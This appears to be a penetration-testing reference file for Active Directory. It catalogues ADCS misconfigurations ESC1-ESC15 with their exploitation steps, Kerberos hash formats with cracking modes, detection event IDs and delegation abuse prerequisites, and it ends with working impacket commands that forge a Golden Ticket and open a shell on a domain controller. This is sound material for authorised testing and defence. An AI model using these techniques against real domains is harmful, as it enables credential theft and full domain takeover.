# active-directory — reference

Deeper tables for lookups mid-engagement. `SKILL.md` is self-sufficient without this file; come here for the full ESC catalog, hash-format specifics, and detection signatures.

## Full ADCS ESC catalog (ESC1-ESC15)

| ESC | Misconfiguration | Exploitation primitive |
|---|---|---|
| ESC1 | Template: `ENROLLEE_SUPPLIES_SUBJECT` + Client Auth/Smart Card Logon EKU + low-priv enroll, no manager approval | Request with `-upn administrator@domain` |
| ESC2 | Template: Any Purpose EKU (or no EKU restriction) + low-priv enroll | Same request pattern as ESC1 |
| ESC3 | Template: Certificate Request Agent EKU + low-priv enroll | Enroll agent cert, use it to request "on behalf of" another user via a second template |
| ESC4 | Template object ACL: `WriteDacl`/`WriteOwner`/`WriteProperty`/`GenericAll` for low-priv principal | Rewrite template flags into ESC1 shape, then exploit |
| ESC5 | Vulnerable ACL on a PKI object other than the template — CA computer object, `NTAuthCertificates`, `Certificate Templates`/`Enrollment Services` containers | Edit the upstream object to enable a later ESC |
| ESC6 | CA flag `EDITF_ATTRIBUTESUBJECTALTNAME2` set | Any template on that CA behaves like ESC1; request any template with `-upn target` |
| ESC7 | Low-priv principal holds `ManageCA` or `ManageCertificates` on the CA | `ManageCA`: flip CA flags (re-enable ESC6) or add officers. `ManageCertificates`: approve a denied/pending request |
| ESC8 | CA has HTTP(S) web enrollment (`/certsrv/certfnsh.asp`) | NTLM relay target — no vulnerable template needed; coerce + relay (see SKILL.md Phase 7) |
| ESC9 | `msPKI-Enrollment-Flag` has `CT_FLAG_NO_SECURITY_EXTENSION` + template has authentication EKU, `StrongCertificateBindingEnforcement` < 2 at the DC | Weak cert-to-account mapping; spoof via UPN/DNS rather than SID |
| ESC10 | `CertificateMappingMethods` on the DC/CA includes UPN mapping (bit `0x4`) rather than requiring the SID extension | Same weak-mapping class as ESC9, exploited via Kerberos PKINIT instead of Schannel |
| ESC11 | CA's ICPR RPC endpoint has `IF_ENFORCEENCRYPTICERTREQUEST` disabled (no packet integrity/encryption required) | Relay over RPC instead of HTTP — same outcome as ESC8 without needing web enrollment |
| ESC13 | Template's issuance policy OID is linked to a group via `msDS-OIDToGroupLink`, template is low-priv enrollable | Enroll → cert carries the OID → group membership granted by the OID link |
| ESC14 | Weak/misconfigured ACE patterns on cert templates not covered by ESC4's direct Write* check | Edit template via the weak ACE, chain into ESC1 |
| ESC15 (EKUwu) | V1 template lacking an authentication EKU can have one added at request time via an unprotected `certificatePolicy`/EKU override | Add Client Auth EKU to a template that didn't originally have it, then exploit as ESC1 |

Certipy labels each of these directly in `certipy find -vulnerable` output — match the label, don't infer the ESC number from the misconfiguration alone, since the numbering is Certipy/SpecterOps convention, not something AD exposes natively.

## Hash and ticket format quick reference

| Artifact | Format | Hashcat mode | Notes |
|---|---|---|---|
| Kerberoast (RC4) | `$krb5tgs$23$*user$domain$spn*$<ciphertext>` | `-m 13100` | Cheapest to crack; anomalous on an AES-capable forest |
| Kerberoast (AES256) | `$krb5tgs$18$*user$domain$spn*$<ciphertext>` | `-m 19700` | Default on Win2012+ forests with AES enabled; far more expensive to crack |
| AS-REP roast | `$krb5asrep$23$user@domain:<ciphertext>` | `-m 18200` | No credential required to request; often higher crack rate than Kerberoast (forgotten accounts) |
| NetNTLMv2 (captured via relay/coercion without relaying) | `user::domain:<challenge>:<response>:<...>` | `-m 5600` | Only relevant when you crack instead of relay — see SKILL.md Phase 7 for the trade-off |
| secretsdump NTDS output | `user:RID:LM_HASH:NT_HASH:::` | n/a (pass-the-hash, not cracked) | `-just-dc-user <name>` scopes to one account; `-just-dc` dumps everything |

## Detection event-ID reference

| Event ID | Source | Fires on | Technique |
|---|---|---|---|
| 4769 | Security (DC) | TGS requested; `Ticket Encryption Type=0x17` (RC4) is the anomaly on AES-capable forests | Kerberoasting |
| 4768 | Security (DC) | AS-REQ; `Pre-Authentication Type=0` is the AS-REP-roast tell | AS-REP roasting; also fires with certificate fields populated during PKINIT (`certipy auth`) |
| 4662 | Security (DC) | Object access; `Properties` referencing `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` / `1131f6ad-...` = replication GUIDs | DCSync |
| 4886 / 4887 | Security (CA) | Certificate requested / issued | ADCS abuse (any ESC) |
| 5136 | Security (DC) | Directory Service object modification | RBCD writes, delegation ACL edits, LDAP-relay self-modification |
| 4624 (type 3, anomalous SID/groups) | Security | Logon with a forged ticket | Golden/Silver Ticket use |

## Delegation prerequisite matrix

| Type | Where the config lives | What you need first | Primitive |
|---|---|---|---|
| Unconstrained | `userAccountControl` / `TrustedForDelegation` on a computer | Compromise of that computer | Capture cached TGTs of anyone who authenticates to it; coerce a privileged account to do so |
| Constrained | `msDS-AllowedToDelegateTo` on the delegating account | Compromise of the delegating account; `TRUSTED_TO_AUTH_FOR_DELEGATION` UAC flag for S4U2Self to work without the victim's own TGT | S4U2Self + S4U2Proxy to the listed SPN(s) |
| RBCD | `msDS-AllowedToActOnBehalfOfOtherIdentity` on the *target* computer | `GenericWrite`/`GenericAll` on the target, or ability to create a computer account (`ms-DS-MachineAccountQuota`, default 10 per domain user) | Point the attribute at a controlled account, then S4U2Self + S4U2Proxy from it |

## Golden Ticket (post-DCSync persistence)

Only against a test-created domain/account, per SKILL.md Boundaries — a Golden Ticket is a 10-year-default TGT forged from the `krbtgt` hash and is itself a durable, high-impact credential.

```bash
impacket-ticketer -nthash <krbtgt_nt_hash> -domain-sid <domain_sid> -domain <domain> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass '<domain>/Administrator@<dc_fqdn>'
```

Domain SID: `impacket-lookupsid '<domain>/<user>:<pass>'@<dc_ip> 0`, or `whoami /user` from Windows with the trailing RID stripped.
